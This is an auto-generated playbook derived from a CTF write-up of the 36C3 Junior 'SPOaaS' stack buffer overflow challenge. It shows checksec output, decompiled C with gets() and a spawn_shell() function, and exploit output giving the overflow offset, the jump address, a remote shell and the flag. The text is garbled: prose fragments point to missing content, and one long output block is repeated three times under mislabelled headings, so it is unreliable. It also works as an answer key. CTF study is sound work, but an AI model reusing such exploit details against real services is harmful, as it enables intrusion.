# SPOaaS

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8F5818BBBC915B92`
> Repository: Dvd848/CTFs
> Original path: 2019_36C3_Junior/SPOaaS.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_36C3_Junior/SPOaaS.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2019 36 C 3 Junior
**Difficulty:** 

## Description

Welcome to Stack Buffer Overflow as a Service! Since modern mitigations made it more difficult to exploit vulnerabilities, we decided to offer an easy and convenient service for everyone to experience the joy of exploiting a stack-based buffer overflow. Simply enter your data and win! nc {target_ip} 22222 A binary file was attached.

## Concept

Welcome to Stack Buffer Overflow as a Service! Since modern mitigations made it more difficult to exploit vulnerabilities, we decided to offer an easy and convenient service for everyone to experience the joy of exploiting a stack-based buffer overflow. Simply enter your data and win! nc {target_ip} 22222 A binary file was attached.

## Objective

Reproduce the documented solution for SPOaaS and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

netcat, python, checksec, file, ghidra

## Phases

### exploitation: Solution

Let's inspect the binary file: Let's open it with Ghidra: This is a very simple buffer overflow. We'll override the return address of stack and jump to: The exploit: The output:

```bash
root@kali:/media/sf_CTFs/36c3/SPOaaS# file stack
stack: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 3.2.0, BuildID[sha1]=076e706085388e7880893724f98034ce9b60bead, not stripped
root@kali:/media/sf_CTFs/36c3/SPOaaS# checksec.sh -f stack
RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified  Fortifiable  FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   68 Symbols      No      0           4stack
```

**Expected:** root@kali:/media/sf_CTFs/36c3/SPOaaS# python exploit.py
[*] '/media/sf_CTFs/36c3/SPOaaS/stack'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Starting local process '/media/sf_CTFs/36c3/SPOaaS/stack': pid 2446
[*] Process '/media/sf_CTFs/36c3/SPOaaS/stack' stopped with exit code -11 (SIGSEGV) (pid 2446)
[+] Parsing corefile...: Done
[*] '/media/sf_CTFs/36c3/SPOaaS/core.2446'
    Arch:      amd64-64-little
    RIP:       0x40068a
    RSP:       0x7fffce3b59d8
    Exe:       '/media/sf_CTFs/36c3/SPOaaS/stack' (0x400000)
    Fault:     0x6761616161616174
[*] Overflow offset: 1352 (8-byte architecture)
[*] spawn_shell() address: 0x40068b
[+] Opening connection to {target_ip} on port 22222: Done
[*] Switching to interactive mode
$ ls
bin
boot
dev
etc
flag.txt
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
stack
sys
tmp
usr
var
$ cat flag.txt
junior-20165bcdbfebe4710bd0a1c168a5e752d9

### exploitation: Solution (command 2)

Let's inspect the binary file: Let's open it with Ghidra: This is a very simple buffer overflow. We'll override the return address of stack and jump to: The exploit: The output:

```c
undefined8 main(void)
{
  setvbuf(stdout,(char *)0x0,2,0);
  stack();
  puts("Thank you for using SBOaaS :)");
  return 0;
}

void stack(void)
{
  char acStack1352 [1352];
  
  puts(
      "\n------------------------------------------------------------------\n                             SBOaaS                             \n------------------------------------------------------------------\n\nWelcome to StackBuffer Overflow as a Service\n\nSince modern mitigations made it more difficult to exploitvulnerabilities,\nwe decided to offer an easy and convenient service for everyone\ntoexperience the joy of exploiting a stack-based buffer overflow.\nSimply enter your data andwin!\n"
      );
  printf("Please enter your data. Good luck!\n> ");
  gets(acStack1352);
  return;
}
```

**Expected:** root@kali:/media/sf_CTFs/36c3/SPOaaS# python exploit.py
[*] '/media/sf_CTFs/36c3/SPOaaS/stack'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Starting local process '/media/sf_CTFs/36c3/SPOaaS/stack': pid 2446
[*] Process '/media/sf_CTFs/36c3/SPOaaS/stack' stopped with exit code -11 (SIGSEGV) (pid 2446)
[+] Parsing corefile...: Done
[*] '/media/sf_CTFs/36c3/SPOaaS/core.2446'
    Arch:      amd64-64-little
    RIP:       0x40068a
    RSP:       0x7fffce3b59d8
    Exe:       '/media/sf_CTFs/36c3/SPOaaS/stack' (0x400000)
    Fault:     0x6761616161616174
[*] Overflow offset: 1352 (8-byte architecture)
[*] spawn_shell() address: 0x40068b
[+] Opening connection to {target_ip} on port 22222: Done
[*] Switching to interactive mode
$ ls
bin
boot
dev
etc
flag.txt
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
stack
sys
tmp
usr
var
$ cat flag.txt
junior-20165bcdbfebe4710bd0a1c168a5e752d9

### exploitation: Solution (command 3)

Let's inspect the binary file: Let's open it with Ghidra: This is a very simple buffer overflow. We'll override the return address of stack and jump to: The exploit: The output:

```c
void spawn_shell(void)

{
  char *local_18;
  undefined8 local_10;
  
  local_18 = "/bin/bash";
  local_10 = 0;
  execve("/bin/bash",&local_18,(char **)0x0);
  return;
}
```

**Expected:** root@kali:/media/sf_CTFs/36c3/SPOaaS# python exploit.py
[*] '/media/sf_CTFs/36c3/SPOaaS/stack'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
[+] Starting local process '/media/sf_CTFs/36c3/SPOaaS/stack': pid 2446
[*] Process '/media/sf_CTFs/36c3/SPOaaS/stack' stopped with exit code -11 (SIGSEGV) (pid 2446)
[+] Parsing corefile...: Done
[*] '/media/sf_CTFs/36c3/SPOaaS/core.2446'
    Arch:      amd64-64-little
    RIP:       0x40068a
    RSP:       0x7fffce3b59d8
    Exe:       '/media/sf_CTFs/36c3/SPOaaS/stack' (0x400000)
    Fault:     0x6761616161616174
[*] Overflow offset: 1352 (8-byte architecture)
[*] spawn_shell() address: 0x40068b
[+] Opening connection to {target_ip} on port 22222: Done
[*] Switching to interactive mode
$ ls
bin
boot
dev
etc
flag.txt
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
stack
sys
tmp
usr
var
$ cat flag.txt
junior-20165bcdbfebe4710bd0a1c168a5e752d9

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_36C3_Junior/SPOaaS.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_36C3_Junior/SPOaaS.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
